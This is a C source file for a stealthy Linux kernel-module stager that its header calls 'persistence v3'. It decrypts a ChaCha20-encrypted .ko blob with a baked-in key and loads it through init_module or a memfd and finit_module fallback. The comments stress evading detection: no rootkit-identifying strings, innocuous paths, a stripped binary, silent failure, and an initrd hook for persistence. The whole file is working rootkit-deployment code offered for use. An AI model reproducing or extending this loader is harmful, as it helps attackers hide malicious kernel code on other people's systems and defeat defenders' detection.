/* stager.c — generic boot-time module stager (persistence v3)
 *
 * Reads an encrypted blob, decrypts with ChaCha20, loads via memfd +
 * finit_module. Contains NO rootkit-identifiable strings: no "singularity",
 * no "rootkit", no "hook", no "hide". All paths are innocuous system-like
 * names. The binary is stripped at build time.
 *
 * Blob format (produced by chacha_tool enc <hexkey>):
 *   [12B nonce][chacha20 ciphertext = .ko]
 * The decryption key is baked in at build time via -DBLOB_KEY='{...}'.
 *
 * Build: gcc -Os -DBLOB_KEY='{0x..,...}' -o stager stager.c chacha20.c && strip stager
 * Usage: stager <blob_path>   (silent on success, no output at all)
 */
#define _GNU_SOURCE
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <stdint.h>
#include <stddef.h>
#include <unistd.h>
#include <fcntl.h>
#include <errno.h>
#include <sys/syscall.h>

#ifndef __NR_finit_module
#define __NR_finit_module 313
#endif
#ifndef __NR_memfd_create
#define __NR_memfd_create 319
#endif

void chacha20_xor(uint8_t *buf, size_t len,
                  const uint8_t key[32], const uint8_t nonce[12],
                  uint32_t counter);

#ifndef BLOB_KEY
#error "BLOB_KEY must be defined at compile time (-DBLOB_KEY='{0x..,...}')"
#endif
static const uint8_t blob_key[32] = BLOB_KEY;

/* silent exit — no messages leak on failure either */
static void die(void) { _exit(1); }

int main(int argc, char **argv)
{
    if (argc < 2) die();

    int fd = open(argv[1], O_RDONLY);
    if (fd < 0) die();

    off_t sz = lseek(fd, 0, SEEK_END);
    if (sz < 12) { close(fd); die(); }
    lseek(fd, 0, SEEK_SET);

    uint8_t *buf = malloc((size_t)sz);
    if (!buf) { close(fd); die(); }

    size_t off = 0;
    while (off < (size_t)sz) {
        ssize_t r = read(fd, buf + off, (size_t)sz - off);
        if (r <= 0) { free(buf); close(fd); die(); }
        off += (size_t)r;
    }
    close(fd);

    uint8_t *nonce = buf, *ct = buf + 12;
    size_t ct_len = (size_t)sz - 12;

    chacha20_xor(ct, ct_len, blob_key, nonce, 1);

    /* Try init_module first: passes decrypted bytes directly from userspace
     * memory — avoids any memfd/finit_module fd-path quirk on older kernels
     * (4.4) where kprobes silently fail to register via finit_module+memfd
     * even though the module loads.  On modern kernels (5.x+) that require
     * finit_module for security policy, init_module returns -EPERM/-ENOSYS
     * and we fall through to the memfd path. */
#ifndef __NR_init_module
#define __NR_init_module 175
#endif
    if (syscall(__NR_init_module, ct, (unsigned long)ct_len, "") == 0) {
        free(buf);
        return 0;
    }

    /* Fallback: memfd + finit_module (works on 5.x+ and in lockdown-off mode) */
    int mfd = (int)syscall(__NR_memfd_create, "cfg", 0);
    if (mfd < 0) { free(buf); die(); }

    off = 0;
    while (off < ct_len) {
        ssize_t w = write(mfd, ct + off, ct_len - off);
        if (w <= 0) { free(buf); close(mfd); die(); }
        off += (size_t)w;
    }
    free(buf);
    lseek(mfd, 0, SEEK_SET);

    if (syscall(__NR_finit_module, mfd, "", 0) != 0 && errno != EEXIST)
        die();   /* EEXIST: already loaded by the initrd hook — success */
    close(mfd);
    return 0;
}
